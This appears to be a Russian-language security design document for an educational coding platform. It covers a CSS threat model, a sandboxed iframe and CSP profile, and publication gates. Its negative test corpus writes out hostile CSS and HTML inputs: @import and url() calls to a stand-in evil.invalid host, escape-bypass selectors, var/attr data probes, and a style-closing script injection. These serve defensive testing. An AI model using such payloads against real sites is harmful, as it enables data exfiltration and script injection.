# FINAL-04A — CSS threat model и обязательный preview gate

**APPROVED COUnT на HEAD16aa445 вместе со всеми шестью рубриками.**
Реализация и покрытие проверками: [FINAL-04B review](final-04-css-implementation-review.md)
и [report13](../final-sprint/13-css-kingdom-implementation.md). Тестовые требования
ниже сохранены; исторический research04A не подменяет актуальный runtime gate.
Это проект новой границы доверия, не объявление безопасного runtime.
Исходный dev `746c18e5c44f2e9c4b538829d09cda8033c6c0bb`; реальный каталог 10/29.
[Общий контракт](../final-sprint/11-css-kingdom-contract.md) задаёт точный язык,
[JSON-пакет](../learning/final-04/css-02-v1.json) — immutable fixtures/домены,
[план](../final-sprint/12-css-implementation-plan.md) — условия будущей реализации.

## 1. Активы, атакующий, доверенные части

Защищаются parent DOM, его API/session/cookies/storage, CSRF token, версионный
Completion/idempotency и доступность Django/browser. Ученик контролирует только
CSS source строку и запросы от своего клиента. Ответ клиента, preview, размеры,
iframe events и postMessage не являются доказательствами прохождения.

Trusted: проверенный код parser/IR gates и developer-owned manifest по точной
паре mission/version. Fixed HTML, одно фиксированное stylesheet, SHA-256, CSS
enum-slot maps и theme enum включены в manifest. DB validation_rules не выбирает
модуль или произвольные конструкции. Repo/CI/dependency compromise — отдельная
граница supply chain: lock hashes, review и audit обязательны, пользовательское
CSS не должно получать возможности «своего» пакета.

Данные: raw code → bounds/preflight → library AST → exact finite IR. Сервер
проверяет target IR и создаёт Completion прежним транзакционным handler.
Независимый клиентский parser строит illustration IR; manifest builder выбирает
только заранее известные числовые enum slots. Никакой строковый source CSS не
попадает ни в trusted React DOM, ни в stylesheet iframe. Даже допустимое неверное
значение рисуется из констант, а не из исходного токена. Missing/unsafe IR — placeholder.

Raw code/tokens/AST/ParseError repr не логируются и не сохраняются. В ответе —
только fixed messages из JSON `feedback_messages`, без echo неизвестного source.
Сохраняются прежние digest/fingerprint и минимальный provenance. Не добавлять
CSS в localStorage, client telemetry, error tracking или дампы запросов.

## 2. Угрозы и обязательные решения

| Угроза | Критичность при нарушении | Контроль / проверяемый результат |
| --- | --- | --- |
| Вставка CSS/HTML в parent; закрытие style/tag | Critical | Только fixed stylesheet/body и enum индексы; raw source ни в cssText/style attrs/innerHTML/insertRule/React style; HTML injection probe не создаёт node |
| CSS URL/import/font tracking, передача данных наружу | High | Нет URL/string/custom-prop токенов/функций; all resource directives none; fixed styles не содержат URL; capture показывает 0 preview requests, даже aborted request считается провалом |
| Escape обход имени/функции/at-rule, parser disagreement | High | Любой raw backslash запрещён; AST types/Raw/recovery reject; одни домены server/client; differential corpus, не browser style sanitizer |
| Browser parser EOF repair / сломанный cascade | High | Closed comments/braces/functions preflight; все ошибки AST fatal; duplicate/important/лишние rules reject; media07 только одно и после базы |
| Чрезмерная глубина, tokens, numbers, память/CPU | High | До AST линейный preflight 32KiB/2048tokens/depth4/comments2KiB; numbers≤8chars; rules≤2/declarations≤16; bounded AST walk, no recursive unbounded conversion |
| Подмена proof / Completing по preview | High | Только server raw CSS → registered id/version target; неизвестные поля запроса reject; не принимать IR/pixels/passed от клиента |
| Cross-owner unlock/replay или старые Completion | High | Прежние guest session/CSRF/Origin/version/idempotency/rates; regression и snapshots PK/version/rules/relations/Completion; atomic dry-run/publication |
| Разрешить больше HTML ради CSS | High | Раздельный новый CSS profile; прежний HTML CSP style-src none и пустой sandbox не меняются; intro01 grammar не расширяется |
| Неправильный CSP hash / parent policy | Medium/High | Один известный static style hash, exact LF bytes; effective parent+child policies тестируются совместно; mismatch/block → placeholder/BLOCKED, не unsafe-inline fallback |
| Показать неверную ширину/старый успешный preview | Medium | Label actual iframe width; invalid source placeholder; stale Attempt state отделён; themes/reduced height/no-overflow cases |
| Дизайн скрывает фокус/текст/кнопку | Medium | Контраст/Dark/Light/reduced motion, DOM order, keyboard, 320px; полный human/a11y gate не подменяется headless |

## 3. CSS policy (v1, не расширять молча)

- **url()/BadURL, @import, @font-face, @charset, @namespace, @supports,
  @container, @keyframes, @layer, @property, @page** — отказ. В частности,
  относительные, https, protocol-relative, file, data и blob источники запрещены.
  В fixed HTML нет img/a/link/form/meta refresh/embedded SVG/iframe; шрифты
  только system-ui/sans-serif, без font-face/local(). Не полагаться только на CSP.
- `var/env/attr/calc/min/max/clamp/image-set/cross-fade/paint/expression` — отказ;
  повторяющиеся/вендорные варианты тоже. Разрешён только `repeat` в Grid-поле,
  с известными числовыми аргументами и без вложенной функции. Нет custom props,
  CSS-wide keywords, arbitrary units, infinity/NaN, exponent/sign arithmetic.
- selectors whitelist — один точный case-sensitive класс. Нельзя :visited,
  :has, :is, :where, attribute selectors, descendant/child/sibling, groups, tag/id,
  namespace, wildcard, nesting. Следовательно CSS не выбирает данные приложения
  или дополнительные элементы fixture и не может кодировать их в resource URL.
- Каждый property/keyword/unit нормализуется из известных token types; значение
  должно совпасть с одним из **конечных** canonical values JSON. Не передавать
  результат general-purpose CSS generator в iframe, даже если AST показался safe.
- Для 07 допускается только одно `@media (max-width:600px)`, следующая за базой
  декларация колонок того же класса; без query lists, nested media или иных props.
  В immutable stylesheet это ровно одна платформенная media ветка с enum slots.

## 4. Точный профиль iframe/CSP

Платформа конструирует srcdoc из доверенных констант. `sandbox=""`,
`referrerpolicy="no-referrer"`; никаких allow-* прав. CSP идёт перед style/body.
Примерная форма (точное значение HASH и bytes хранятся в каждом JSON):

```text
default-src 'none'; script-src 'none';
style-src 'sha256-HASH'; style-src-elem 'sha256-HASH'; style-src-attr 'none';
img-src 'none'; font-src 'none'; connect-src 'none'; media-src 'none';
object-src 'none'; frame-src 'none'; worker-src 'none'; manifest-src 'none';
form-action 'none'; base-uri 'none'
```

HASH — base64 SHA-256 **только фиксированного platform stylesheet**, не хэш
текущего решения ученика. Не добавлять unsafe-inline/unsafe-eval или доступ к
ресурсным origin. Stylesheet literal не допускает `</style`; builder использует
доверенный source manifest, никакой user string serialization. Подпись к fixture
и ошибка — escaped React text; wrapper attrs берутся из enum table.

Empty sandbox даёт opaque origin: чтение parent DOM, cookie/localStorage/sessionStorage
блокируется. Scripts/forms/popups/downloads/top-navigation не разрешены. Self
navigation нельзя обещать блокировать одним неподдерживаемым navigate-to: в нашем
языке/HTML вообще нет источника navigation, URL, anchor/form/meta refresh или JS.
Playwright/DevTools injection при research — privilege тестового инструмента,
не возможность ученика. CSP не заменяет отсутствие таких активных конструкций.
Никакого JS bridge/postMessage, client completion channel или доступа к API из frame.

srcdoc наследует ограничения parent CSP. Для deployment с parent style-src none
конкретный fixed hash должен быть разрешён в родительском response policy,
если CSS preview нужен; эта policy и child policy применяются одновременно.
Разрешать только проверенные hashes platform assets; HTML child style-src none
продолжает блокировать все стили. Если inherited policy невозможно согласовать,
**BLOCKED**: нельзя тихо переходить на inline CSS, blob, другой sandbox или новый
origin. Перенос на новый origin — отдельный design review, не этот контракт.

Документационные основания:
[MDN style-src hashes](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/style-src),
[MDN iframe sandbox](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe),
[tinycss2 API](https://doc.courtbouillon.org/tinycss2/stable/api_reference.html),
[CSS Tree parser](https://github.com/csstree/csstree).

## 5. Обязательный общий негативный corpus

Ниже — **тестовые спецификации**, ещё не выполнение новых validators. `R` означает
полный reference соответствующего JSON. Если указано append/replace, это точная
операция над R. Вводы внутри 32KiB дают `passed:false`, ни одного Completion,
preview placeholder и ноль frame network; HTTP bounds/CSRF/rate сохраняют прежние
HTTP-статусы без Attempt. Допускается failed Attempt для корректно принятого API
запроса с неверным CSS — это обычная отрицательная обратная связь.

| ID | Ввод / процедура | Ожидаемый отказ |
| --- | --- | --- |
| S01 | append `@import "https://evil.invalid/x.css";` | at-rule/string |
| S02 | заменить допустимое значение на `url(https://evil.invalid/x)` | URL/function |
| S03 | заменить значение на `url(/api/progress/)` | relative resource тоже forbidden |
| S04 | заменить значение на `url(data:text/css,x)` | data forbidden |
| S05 | заменить значение на `url(blob:https://app.invalid/id)` | blob forbidden |
| S06 | append `@font-face{font-family:x;src:url(https://evil.invalid/f)}` | at-rule/font fetch |
| S07 | заменить значение на `image-set(url(https://evil.invalid/x) 1x)` | nested resource function |
| S08 | `.t\65 am` вместо допустимого селектора | любой raw backslash |
| S09 | `\62 ackground-color` вместо property или `u\72l(...)` вместо value | escape не обходит AST allowlist |
| S10 | заменить value на `var(--secret)`; добавить `--secret:red` | variable/custom property |
| S11 | добавить `content:attr(data-token)` | attr/generated-content |
| S12 | selector `body`, `*`, `#app`, `[data-token]`, `.team:has(*)` | selector scope |
| S13 | `.team,.other` или `.team .member` | list/combinator |
| S14 | две одинаковые declarations, включая background alias | duplicate после normalization |
| S15 | `!important`, в том числе с comments между ! и important | priority запрещён |
| S16 | append `</style><script>parent.document.body.dataset.bad=1</script>` | preflight/HTML injection; ноль nodes/parent mutations |
| S17 | незакрытый comment, quote, `{`, `(`; EOF repair | fatal syntax, не recovery |
| S18 | NUL, суррогат/invalid UTF-8, CDO/CDC/HTML comment tokens | прежний UTF-8 guard / preflight |
| S19 | 32769 UTF-8 bytes либо 65537 body bytes | HTTP413; отдельно граница 32768 с корректной простой CSS+comment policy |
| S20 | 2049 tokens / depth5 / 17 declarations / третье rule / второе media | complexity раньше AST walk |
| S21 | 9 numeric characters, signed/exponent `1e9px`, `NaN`, 99999999px | numeric shape/value domain |
| S22 | `calc(1px + 1px)`, nested repeat, minmax/subgrid/auto-fit | неизвестная функция/shape |
| S23 | media599/601, `not screen`, comma query, and/or/range, nested media | exact media policy |
| S24 | media до base или extra gap/property в media07 | ordering/scope |
| S25 | передать id/version вне registry, version2 или check_type от клиента | unsupported/stale/unknown field; Completion не создаётся |
| S26 | forged passed/IR/geometry/owner, чужой guest/key, locked deep link | server authority/owner/prereq |
| S27 | cookie/storage/parent read, window.open/top-nav/form/download injection от test harness | sandbox/CSP/отсутствие активных узлов; ноль leaks |
| S28 | неверный stylesheet digest или неизвестный enum index/profile | static placeholder, без CSS fallback |
| S29 | parent style-none; затем parent fixed-hash+child HTML style-none | первый CSS BLOCKED; второй HTML по-прежнему без styles |
| S30 | незахэшированный style/inline style attr с URL под test harness | CSP block, ноль requests даже attempted/aborted |

Каждый generic injection прогоняется через шесть mission/version profiles; свойства
или селекторы подставляются в соответствующий R. Список структурных test_cases
каждого JSON обязателен дополнительно. Positive: case/whitespace/comments/property
order/последняя semicolon, normalized числа, background alias03 и explicit tracks06/07.
Одно представление, принятое сервером, не должно терять эффект в клиентской схеме;
disagreement → implementation blocker, не silently different PASS.

Для DoS boundary генерировать именно отдельно count/depth/numeric/bytes inputs;
например огромный comment может первым нарушить comments2KiB, это не доказательство
token limit. Замерить linear preflight, library parse и IR walk на максимальных
inputs в указанной CI-среде; timeout/MemoryError никогда не PASS. Known syntax
errors — feedback, неожиданный сбой — существующий sanitized failure+rollback.

## 6. Gate до публикации

1. Shared corpus server/client, negative security cases all fail closed.
2. Network listener до ввода; измерять frame-initiated запросы и неожиданные app
   запросы, не запрещая нужный родительский Attempt API. Даже blocked attempt к
   canary endpoint — failure allowlist. Проверить raw source нигде не applied.
3. Реальные Chromium/Firefox/Edge: hashes, sandbox, CSP parent+child, body isolation,
   отсутствие активных элементов/получения storage, две темы и reduced motion.
4. Geometry oracle known fixtures в 240/320/390/600/601/768/1024 CSS px; отличие
   проверок серверного IR от arbitrary screenshot acceptance явно сохраняется.
5. HTTP chain html01→css01→02→03→04 и 03→05→06→07, stale409, lost-response exact
   retry/replay/conflict, foreign Origin/CSRF403, source413, rate429, owner isolation,
   concurrency/retention/fail-closed/backup restore и old Completion snapshots.
6. Full old HTML10 runtime regressions до добавления CSS; затем CSS7/7/catalog16.
   Не менять production rates/reset реальные данные ради теста.
7. Независимое security review новой границы; без открытых Critical/High. Полный
   physical/a11y/педагогический review и deployment TLS/ACL/CSP/scheduler/backups
   остаются отдельными release gates. Ручное QA сейчас NOT RUN (owner-deferred).

## 7. Что доказано именно FINAL-04A

Изолированный static-fixture architecture probe Edge 159.0.4402.78 завершился
**25/25 PASS**: 21 fixture/viewport config, четыре CSP cases; network ledger пуст.
Он проверяет только platform constants, selected enum states, часть geometry и
изоляцию; **не реализует CSS lexer/validator, Attempt, publisher или capability**.
Через local file подтвердились parent/child CSP composition и запрет незахэшированного
style. Прямой page.setContent был нестабилен (context closed), поэтому не использован
как evidence завершённого probe. Репродукция/helper и future gate — в плане.
Новый общий adversarial parser corpus, Firefox/Chrome для нового профиля и physical
QA — **NOT RUN**; их нельзя объявить PASS по research одному браузеру.

## Ограничение публичных рубрик

`private_criteria`, reference и все тестовые спецификации публичного репозитория
не секретны. API/bundle их не отправляет как лишние поля; это minimization,
не контроль доступа и не anti-cheat. Security properties не должны зависеть
от незнания правильного CSS или содержимого этих документов.
